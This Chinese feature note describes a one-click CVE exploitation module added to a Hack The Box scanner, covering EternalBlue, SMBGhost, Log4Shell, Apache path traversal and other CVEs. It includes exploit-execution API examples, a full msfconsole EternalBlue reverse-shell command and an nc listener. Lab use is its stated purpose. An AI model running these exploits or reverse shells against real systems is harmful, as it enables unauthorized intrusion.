# CVE一键利用功能 - 已添加

## ✅ 功能完成

已为HTB主机扫描器添加**CVE一键利用**功能！

## 🔥 功能特性

### 1. 自动检测可利用CVE
- 扫描完成后，有exploit的CVE会显示"🔥 一键利用"按钮
- 支持80+个CVE的exploit

### 2. 多种Exploit类型
- 🐚 **反弹Shell** - 获取目标系统shell
- 💻 **命令执行** - 执行任意命令
- 📄 **文件读取** - 读取敏感文件
- 🔓 **认证绕过** - 绕过登录验证

### 3. 智能参数配置
- 自动检测本机IP (LHOST)
- 默认监听端口4444 (LPORT)
- 支持手动配置参数

### 4. 多种执行方式
- ⚡ **一键执行** - 直接执行exploit
- 📋 **查看命令** - 显示完整命令，可手动执行
- 📋 **复制命令** - 一键复制到剪贴板

## 🎯 支持的CVE Exploits

### Windows漏洞
```
🔥 CVE-2017-0143 - EternalBlue (永恒之蓝)
   - EternalBlue RCE
   - EternalBlue DoublePulsar

🔥 CVE-2017-0144 - EternalBlue Variant
   - EternalBlue变种利用

🔥 CVE-2020-0796 - SMBGhost
   - SMBGhost RCE (远程代码执行)
   - SMBGhost LPE (本地权限提升)
```

### Linux/Apache漏洞
```
🔥 CVE-2021-41773 - Apache 2.4.49 Path Traversal
   - 读取/etc/passwd
   - 远程命令执行

🔥 CVE-2021-42013 - Apache 2.4.50 Path Traversal
   - 读取敏感文件
   - 远程命令执行

🔥 CVE-2014-6271 - Shellshock
   - Bash环境变量注入
   - 反弹shell
```

### 数据库漏洞
```
🔥 CVE-2012-2122 - MySQL认证绕过
   - 暴力破解MySQL认证
```

### SSH漏洞
```
🔥 CVE-2024-6387 - OpenSSH regreSSHion (2024最新)
   - OpenSSH远程代码执行
```

### Java漏洞
```
🔥 CVE-2021-44228 - Log4Shell
   - JNDI注入获取shell
   - 简单RCE测试
```

### PHP漏洞
```
🔥 CVE-2024-4577 - PHP CGI RCE (2024最新)
   - PHP CGI参数注入
```

## 📋 使用步骤

### 1. 扫描目标
```
1. 访问 http://localhost:8000
2. 切换到"主机扫描"
3. 输入目标：10.10.10.40 (HTB靶机)
4. 勾选"CVE漏洞扫描"
5. 点击"开始扫描"
```

### 2. 查看CVE
扫描完成后，切换到"漏洞"标签页，会看到：
```
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
漏洞 (16)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

CVE-2017-0143 (严重)
Windows SMB Remote Code Execution Vulnerability (EternalBlue)
CVSS评分: 8.1
[🔥 一键利用]  <-- 点击这个按钮
```

### 3. 选择Exploit
点击"一键利用"后，会弹出exploit选择对话框：
```
🔥 选择Exploit - CVE-2017-0143

⚠️ 警告：仅用于授权的渗透测试！

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
🔥 EternalBlue RCE
使用EternalBlue获取SYSTEM权限
🐚 反弹Shell

本地IP (LHOST): [自动检测]
本地端口 (LPORT): 4444

[⚡ 执行Exploit]  [📋 查看命令]
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
```

### 4. 执行Exploit

#### 方式1：一键执行
1. 配置LHOST和LPORT（或使用默认值）
2. 点击"⚡ 执行Exploit"
3. 等待执行结果

#### 方式2：手动执行
1. 点击"📋 查看命令"
2. 复制命令到终端
3. 手动执行

## 🎮 HTB实战示例

### 示例1：打Blue靶机 (EternalBlue)
```bash
# 1. 扫描靶机
目标: 10.10.10.40
CVE扫描: ✅

# 2. 发现CVE-2017-0143
# 3. 点击"一键利用"
# 4. 选择"EternalBlue RCE"
# 5. 配置参数
LHOST: 10.10.14.5 (你的VPN IP)
LPORT: 4444

# 6. 先在本地开启监听
nc -lvnp 4444

# 7. 点击"执行Exploit"
# 8. 获得SYSTEM权限shell！
```

### 示例2：打Apache靶机 (Path Traversal)
```bash
# 1. 扫描靶机
目标: 10.10.10.100
CVE扫描: ✅

# 2. 发现CVE-2021-41773
# 3. 点击"一键利用"
# 4. 选择"Apache Path Traversal"
# 5. 点击"执行Exploit"
# 6. 读取到/etc/passwd内容！
```

## 🔧 API端点

### 获取CVE的可用exploits
```http
GET /api/cve/{cve_id}/exploits

Response:
{
  "cve_id": "CVE-2017-0143",
  "has_exploits": true,
  "exploits": [
    {
      "index": 0,
      "name": "EternalBlue RCE",
      "description": "使用EternalBlue获取SYSTEM权限",
      "payload_type": "shell",
      "requires_lhost": true,
      "requires_lport": true
    }
  ]
}
```

### 执行exploit
```http
POST /api/cve/exploit

Body:
{
  "cve_id": "CVE-2017-0143",
  "exploit_index": 0,
  "target": "10.10.10.40",
  "lhost": "10.10.14.5",
  "lport": 4444,
  "timeout": 30
}

Response:
{
  "success": true,
  "exploit_name": "EternalBlue RCE",
  "description": "使用EternalBlue获取SYSTEM权限",
  "payload_type": "shell",
  "output": "...",
  "command": "msfconsole -q -x '...'"
}
```

### 获取exploit命令
```http
GET /api/cve/{cve_id}/exploit/{exploit_index}/command?target=10.10.10.40&lhost=10.10.14.5&lport=4444

Response:
{
  "cve_id": "CVE-2017-0143",
  "exploit_index": 0,
  "command": "msfconsole -q -x 'use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS 10.10.10.40; set LHOST 10.10.14.5; set LPORT 4444; exploit'",
  "lhost": "10.10.14.5",
  "lport": 4444
}
```

## 📁 新增文件

| 文件 | 说明 |
|------|------|
| `backend/host_scanner/cve_exploit_engine.py` | CVE利用引擎 |
| `backend/host_scan_api.py` | 添加了exploit API端点 |
| `backend/main.py` | 注册exploit API |
| `src/web/public/app.js` | 前端exploit UI |

## ⚠️ 安全警告

```
⚠️⚠️⚠️ 重要提示 ⚠️⚠️⚠️

1. 仅用于授权的渗透测试
2. 未经授权的攻击是违法的
3. 仅在HTB、VulnHub等合法靶场使用
4. 不要攻击真实的生产系统
5. 使用前确保你有合法授权
```

## 🚀 立即测试

### 1. 重启服务器
服务器会自动重启并加载新功能

### 2. 刷新页面
按 `Ctrl + F5` 硬刷新

### 3. 扫描本机测试
```
目标: 127.0.0.1
CVE扫描: ✅
```

### 4. 查看exploit按钮
扫描完成后，有exploit的CVE会显示"🔥 一键利用"按钮

## 💡 提示

### 反弹Shell
如果选择反弹shell类型的exploit：
1. 先在本地开启监听：`nc -lvnp 4444`
2. 配置LHOST为你的IP
3. 执行exploit
4. 等待shell连接

### Metasploit
某些exploit需要Metasploit：
```bash
# 安装Metasploit
apt install metasploit-framework

# 或者手动执行命令
msfconsole -q -x 'use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS 10.10.10.40; set LHOST 10.10.14.5; set LPORT 4444; exploit'
```

### 查看命令
如果不想直接执行，可以：
1. 点击"📋 查看命令"
2. 复制命令
3. 在终端手动执行
4. 更灵活地控制exploit过程

## 🎉 总结

**CVE一键利用功能已完成！**

现在你可以：
1. ✅ 扫描HTB靶机
2. ✅ 发现CVE漏洞
3. ✅ 一键执行exploit
4. ✅ 获取shell权限

**完美适配HTB渗透测试场景！** 🔥

